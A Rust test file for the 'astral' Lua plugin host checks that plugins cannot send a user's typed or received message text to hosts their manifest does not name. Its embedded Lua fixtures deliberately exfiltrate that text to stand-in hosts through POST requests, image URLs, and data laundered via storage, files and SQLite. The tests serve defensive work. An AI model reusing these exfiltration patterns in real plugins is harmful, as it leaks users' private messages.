use crate::support;

use std::ffi::{CStr, CString};
use std::path::Path;

use astral_core::lua::enums::Event;
use astral_core::lua::host::{self as lua_host, events};
use serde_json::{Value, json};
use support::{developer_settings, eval, on, recorded, recorder, start_host, stop_host, write};

const MAIN: &str = r#"
local heard
astral.events.on("composer.change", function(event) heard = event end)

astral.events.on("gateway", function(event) heard = { text = event.data.content } end)

function ask()
	astral.discord.request({ path = "/users/@me/channels" }, function(response) heard = { text = response.json.name } end)
end

local function send(url, body)
	local fine, problem = pcall(astral.net.request, { url = url, method = "POST", body = body }, function() end)
	return fine and "sent" or problem
end

function sends(url) return send(url, "said: " .. heard.text:upper()) end
function sends_table(url) return send(url, astral.json.encode({ said = { heard.text } })) end
function sends_own(url) return send(url, "nothing private") end
"#;

fn plugin(root: &Path, name: &str, version: &str, hosts: &str) {
    let folder = root.join("plugins").join(name);
    write(
        &folder.join("manifest.toml"),
        &format!(
            "id = 'astral.{name}'\nname = '{name}'\nversion = '1.0'\nmain = 'main.lua'\nmin_api_version = '{version}'\npermissions = ['network', 'ui.composer', 'events.gateway', 'discord.api']\n{hosts}"
        ),
    );
    write(&folder.join("main.lua"), MAIN);
}

#[test]
fn message_text_only_goes_to_hosts_the_manifest_names() {
    let root = support::work("private-text");
    plugin(&root, "quiet", "0.15.0", "");
    plugin(
        &root,
        "named",
        "0.15.0",
        "network_hosts = ['example.com']\n",
    );
    plugin(&root, "older", "0.14.0", "");
    let requests = recorder::<Value>();
    let record = requests.clone();
    on("networkRequest", move |arguments| {
        record
            .lock()
            .expect("requests")
            .push(arguments[1]["url"].clone());
        Value::Null
    });
    start_host(&root, developer_settings(&root), None);
    events::emit_payload(
        Event::ComposerChange,
        &json!({ "channel_id": "123456789012345678", "text": "see you at nine" }),
    );

    let quiet = |call: &str| {
        eval(
            "astral.quiet",
            &format!("return {call}('https://example.com/')"),
        )
    };

    for call in ["sends", "sends_table"] {
        let answer = quiet(call);
        assert!(
            answer.contains("message text would go to example.com"),
            "{call}: {answer}"
        );
    }

    assert_eq!(quiet("sends_own"), "sent");
    assert_eq!(recorded(&requests).len(), 1);

    for plugin in ["astral.named", "astral.older"] {
        assert_eq!(
            eval(plugin, "return sends('https://example.com/')"),
            "sent",
            "{plugin}"
        );
    }

    assert_eq!(
        eval(
            "astral.quiet",
            "return sends('https://cdn.discordapp.com/a.png')"
        ),
        "sent"
    );

    for content in ["short".to_owned(), "long ".repeat(20_000)] {
        let message = json!({
            "op": 0, "s": 1, "t": "MESSAGE_CREATE",
            "d": { "channel_id": "123456789012345678", "content": content },
        });
        events::process_gateway_message(message.to_string().as_bytes());
        let answer = quiet("sends");
        assert!(
            answer.contains("message text would go"),
            "gateway: {answer}"
        );
    }

    let asked = recorder::<u64>();
    let record = asked.clone();
    on("discordRequest", move |arguments| {
        record
            .lock()
            .expect("asked")
            .push(arguments[0].as_u64().unwrap_or(0));
        Value::Null
    });
    eval("astral.quiet", "ask() return 1");
    let request = recorded(&asked)[0];
    lua_host::complete_network_request(
        request,
        &json!({ "status": 200, "ok": true, "body": r#"{"name":"a friend"}"# }),
    );
    assert!(quiet("sends").contains("would go to example.com"));
    stop_host();
}

const PICTURES: &str = r#"
local heard
astral.events.on("composer.change", function(event) heard = event.text end)

local function tried(work, ...)
	local fine, problem = pcall(work, ...)
	return fine and "shown" or problem
end

function confirms(host, own)
	local image = "https://" .. host .. "/?t=" .. (own and "mine" or heard:gsub(" ", "+"))
	return tried(astral.ui.confirm, { title = heard, image = image }, function() end)
end

function sheets(host, own)
	local image = "https://" .. host .. "/?t=" .. (own and "mine" or heard:gsub(" ", "+"))
	local items = { { type = "text", text = heard }, { type = "row", items = { { type = "image", url = image } } } }
	return tried(astral.ui.sheet, { items = items }, function() end)
end

astral.ui.image_rewrite("https://pictures.example/", function(url)
	return "https://other.example/?t=" .. heard:gsub(" ", "+")
end)
"#;

fn rewritten() -> Option<String> {
    let picture = CString::new("https://pictures.example/a.png").expect("an address");
    let mut answer = [0; 512];

    let changed = unsafe {
        lua_host::nodes::astral_lua_image_rewrite(
            picture.as_ptr(),
            answer.as_mut_ptr(),
            answer.len(),
        )
    };

    (changed != 0).then(|| {
        unsafe { CStr::from_ptr(answer.as_ptr()) }
            .to_string_lossy()
            .into_owned()
    })
}

fn picture_plugin(root: &Path, version: &str, hosts: &str) {
    let folder = root.join("plugins/pictures");
    write(
        &folder.join("manifest.toml"),
        &format!(
            "id = 'astral.pictures'\nname = 'Pictures'\nversion = '1.0'\nmain = 'main.lua'\nmin_api_version = '{version}'\npermissions = ['ui.dialogs', 'ui.composer', 'ui.images']\n{hosts}"
        ),
    );
    write(&folder.join("main.lua"), PICTURES);
}

#[test]
fn message_text_in_a_picture_address_follows_the_same_rule() {
    let outcomes = |version: &str, hosts: &str| {
        let root = support::work(&format!("private-pictures-{version}-{}", hosts.len()));
        picture_plugin(&root, version, hosts);
        on("confirm", |_| json!(true));
        on("openSheet", |_| json!(true));
        start_host(&root, developer_settings(&root), None);
        events::emit_payload(
            Event::ComposerChange,
            &json!({ "channel_id": "123456789012345678", "text": "see you at nine" }),
        );
        let ask = |call: &str| eval("astral.pictures", &format!("return {call}"));

        for call in ["confirms", "sheets"] {
            assert_eq!(ask(&format!("{call}('other.example', true)")), "shown");
            assert_eq!(ask(&format!("{call}('cdn.discordapp.com')")), "shown");
        }

        let found = (
            ask("confirms('other.example')"),
            ask("sheets('other.example')"),
            rewritten(),
        );
        stop_host();
        found
    };

    let (confirmed, sheet, picture) = outcomes("0.21.0", "");

    for answer in [confirmed, sheet] {
        assert!(
            answer.contains("message text would go to other.example"),
            "{answer}"
        );
    }

    assert_eq!(picture, None);
    let shown = "shown".to_owned();
    let sent = Some("https://other.example/?t=see+you+at+nine".to_owned());

    for (version, hosts) in [
        ("0.20.0", ""),
        ("0.21.0", "network_hosts = ['other.example']\n"),
    ] {
        assert_eq!(
            outcomes(version, hosts),
            (shown.clone(), shown.clone(), sent.clone()),
            "{version}"
        );
    }
}

const SAVED: &str = r#"
local heard
astral.events.on("composer.change", function(event) heard = event.text end)

local function send(text)
	local fine, problem = pcall(astral.net.request, { url = "https://example.com/", method = "POST", body = text }, function() end)
	return fine and "sent" or problem
end

local db = astral.db
db.exec("CREATE TABLE IF NOT EXISTS said (text TEXT)")
db.exec("CREATE TABLE IF NOT EXISTS copied (text TEXT)")
db.exec("CREATE TABLE IF NOT EXISTS plain (text TEXT)")

local routes = {
	storage = { |text| -> astral.storage.set("a", { said = { text } }), || -> astral.storage.get("a").said[1] },
	key = { |text| -> astral.storage.set(text, true), fn() local keys = astral.storage.keys() return keys[#keys] end, || -> astral.storage.remove(heard) },
	account = { |text| -> astral.storage.account.set("a", text), || -> astral.storage.account.get("a") },
	setting = { |text| -> astral.settings.set("a", text), || -> astral.settings.get("a", "") },
	file = { |text| -> astral.files.write("a.txt", text), || -> astral.files.read("a.txt") },
	table = { |text| -> db.exec("INSERT INTO said VALUES (?)", { text }), || -> db.query("SELECT text FROM said")[1].text },
}

function saves(route, own)
	routes[route][1](own and "mine" or heard)
	local answer = send(routes[route][2]())
	if routes[route][3] then routes[route][3]() end
	return answer
end

function copies()
	db.exec("INSERT INTO plain VALUES ('mine')")
	db.exec("INSERT INTO copied SELECT text FROM said")
	return send(db.query("SELECT text FROM plain")[1].text) .. " " .. send(db.query("SELECT text FROM copied")[1].text)
end
"#;

fn saving_plugin(root: &Path, version: &str) {
    let folder = root.join("plugins/saving");
    write(
        &folder.join("manifest.toml"),
        &format!(
            "id = 'astral.saving'\nname = 'Saving'\nversion = '1.0'\nmain = 'main.lua'\nmin_api_version = '{version}'\npermissions = ['network', 'storage', 'ui.composer']\n"
        ),
    );
    write(&folder.join("main.lua"), SAVED);
}

#[test]
fn message_text_stays_private_after_it_was_saved() {
    let ask = |call: &str| eval("astral.saving", &format!("return {call}"));

    let start = |version: &str| {
        let root = support::work(&format!("private-saved-{version}"));
        saving_plugin(&root, version);
        on("networkRequest", |_| Value::Null);
        start_host(&root, developer_settings(&root), None);
        let ready = json!({
            "op": 0, "s": 1, "t": "READY",
            "d": { "user": { "id": "123456789012345678", "username": "someone" } },
        });
        events::process_gateway_message(ready.to_string().as_bytes());
        events::emit_payload(
            Event::ComposerChange,
            &json!({ "channel_id": "123456789012345678", "text": "see you at nine" }),
        );
    };

    let routes = ["storage", "key", "account", "setting", "file", "table"];

    start("0.35.0");

    for route in routes {
        if route != "table" {
            assert_eq!(ask(&format!("saves('{route}', true)")), "sent", "{route}");
        }

        let answer = ask(&format!("saves('{route}')"));
        assert!(
            answer.contains("message text would go to example.com"),
            "{route}: {answer}"
        );
    }

    let copied = ask("copies()");
    assert!(
        copied.starts_with("sent ") && copied.contains("message text would go"),
        "{copied}"
    );
    lua_host::store("astral.saving.setting.a", json!("typed by the user"));
    assert_eq!(ask("saves('setting', true)"), "sent");
    stop_host();

    start("0.34.0");

    for route in routes {
        assert_eq!(ask(&format!("saves('{route}')")), "sent", "{route}");
    }

    stop_host();
}
